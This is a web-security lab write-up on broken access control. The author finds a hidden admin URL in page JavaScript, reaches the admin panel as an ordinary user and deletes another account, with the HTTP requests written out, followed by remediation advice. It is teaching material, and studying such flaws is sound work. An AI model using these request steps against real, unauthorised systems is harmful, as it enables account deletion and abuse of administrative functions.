# Lab: Unprotected Admin Functionality with Unpredictable URL

## 1. Vulnerability Overview

This lab demonstrates a Broken Access Control vulnerability where an administrative panel is exposed through an unpredictable URL.

Although the admin panel URL is difficult to guess, the application discloses its location in the HTML source code through a JavaScript snippet.

More importantly, the application hides the admin navigation link from ordinary users using a client-side condition but does not properly enforce server-side authorization on the administrative endpoint.

As a result, an ordinary application user can discover the hidden endpoint, access the admin panel, and delete another user.

**Vulnerability:** Broken Access Control – Unprotected Admin Functionality

**Root Cause:** Relying on an unpredictable URL and client-side UI restrictions instead of server-side authorization.

## 2. Admin Endpoint Discovery

I started by inspecting the application's homepage HTML source using `Ctrl + U`.

During source inspection, I discovered the following JavaScript:

```javascript
var isAdmin = false;

if (isAdmin) {
   var topLinksTag = document.getElementsByClassName("top-links")[0];

   var adminPanelTag = document.createElement('a');
   adminPanelTag.setAttribute('href', '/admin-i71vca');
   adminPanelTag.innerText = 'Admin panel';

   topLinksTag.append(adminPanelTag);

   var pTag = document.createElement('p');
   pTag.innerText = '|';
   topLinksTag.appendChild(pTag);
}
```

The important part was:

```javascript
adminPanelTag.setAttribute('href', '/admin-i71vca');
```

This revealed the administrative endpoint:

```text
/admin-i71vca
```

Although `isAdmin` was set to `false`, the endpoint was still visible in the HTML source.

The JavaScript condition only controlled whether the admin navigation link would be displayed. It did not establish actual access control over the endpoint.

## 3. Accessing the Admin Panel

After discovering the endpoint, I directly visited:

```http
GET /admin-i71vca HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
```

The server responded with:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the administrative Users section:

```html
<section>
    <h1>Users</h1>

    <div>
        <span>wiener - </span>
        <a href="/admin-i71vca/delete?username=wiener">Delete</a>
    </div>

    <div>
        <span>carlos - </span>
        <a href="/admin-i71vca/delete?username=carlos">Delete</a>
    </div>
</section>
```

This confirmed that the administrative functionality was accessible without obtaining administrator privileges.

## 4. Exploitation – Deleting Carlos

After identifying the deletion endpoint from the admin panel's HTML response, I sent the following request through Caido:

```http
GET /admin-i71vca/delete?username=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
```

The server responded:

```http
HTTP/1.1 302 Found
Location: /admin-i71vca
```

The server redirected the browser back to the admin panel after processing the deletion request.

I followed the redirect, which generated another request:

```http
GET /admin-i71vca HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
```

The updated response showed only:

```html
<section>
    <h1>Users</h1>

    <div>
        <span>wiener - </span>
        <a href="/admin-i71vca/delete?username=wiener">Delete</a>
    </div>
</section>
```

The `carlos` entry was no longer present.

The lab status changed to **Solved**.

## 5. Vulnerability Analysis

Two security weaknesses made this attack possible.

**1. Security Through Obscurity**

The application used an unpredictable administrative URL, assuming that users would not discover it.

However, the URL was explicitly disclosed in the publicly accessible HTML source.

An unpredictable endpoint provides no meaningful protection when its location can be discovered through application resources.

**2. Missing Server-Side Authorization**

The application used the following client-side condition:

```javascript
if (isAdmin) {
    // Display admin navigation link
}
```

This only determines whether the navigation link appears in the browser.

Hiding an administrative link does not prevent users from directly requesting the corresponding endpoint.

The server must independently verify the user's authorization whenever an administrative resource or action is requested.

## 6. Attack Flow

1. Inspect the homepage HTML source.
2. Identify the administrative endpoint from the JavaScript.
3. Directly request the discovered endpoint.
4. Confirm that the admin panel responds successfully.
5. Identify the user deletion endpoint from the returned HTML.
6. Send a request to delete `carlos`.
7. Follow the redirect and verify that the user has been removed.

## 7. Impact

An ordinary authenticated user could access administrative functionality without administrator privileges.

Depending on the available administrative features, this type of vulnerability could allow unauthorized user deletion, account management, privilege changes, or other administrative operations.

The demonstrated impact in this lab was unauthorized deletion of another user account.

## 8. Remediation

- Enforce server-side role-based access control on every administrative endpoint.
- Verify the user's permissions before executing administrative actions.
- Never rely on hidden navigation links or unpredictable URLs as security controls.
- Avoid exposing unnecessary internal application routes in client-side resources.
- Use appropriate HTTP methods for state-changing operations, such as POST or DELETE, instead of GET.
- Implement CSRF protection for sensitive state-changing actions.

## 9. Key Learning Points

- Unpredictable URLs do not provide proper access control.
- HTML source inspection can reveal endpoints that are not visible in the application's navigation.
- Client-side JavaScript conditions cannot enforce server-side authorization.
- Direct endpoint access should be tested independently of the application's UI.
- A successful `200 OK` response from an administrative endpoint is worth investigating, but the returned functionality and actual unauthorized actions must also be verified.
- A `302 Found` response after an action does not necessarily mean the action failed. Verify the resulting application state.

**Main Takeaway:** Never assume an administrative endpoint is protected simply because its URL is unpredictable or its navigation link is hidden. Authorization must be enforced on the server for every administrative request.
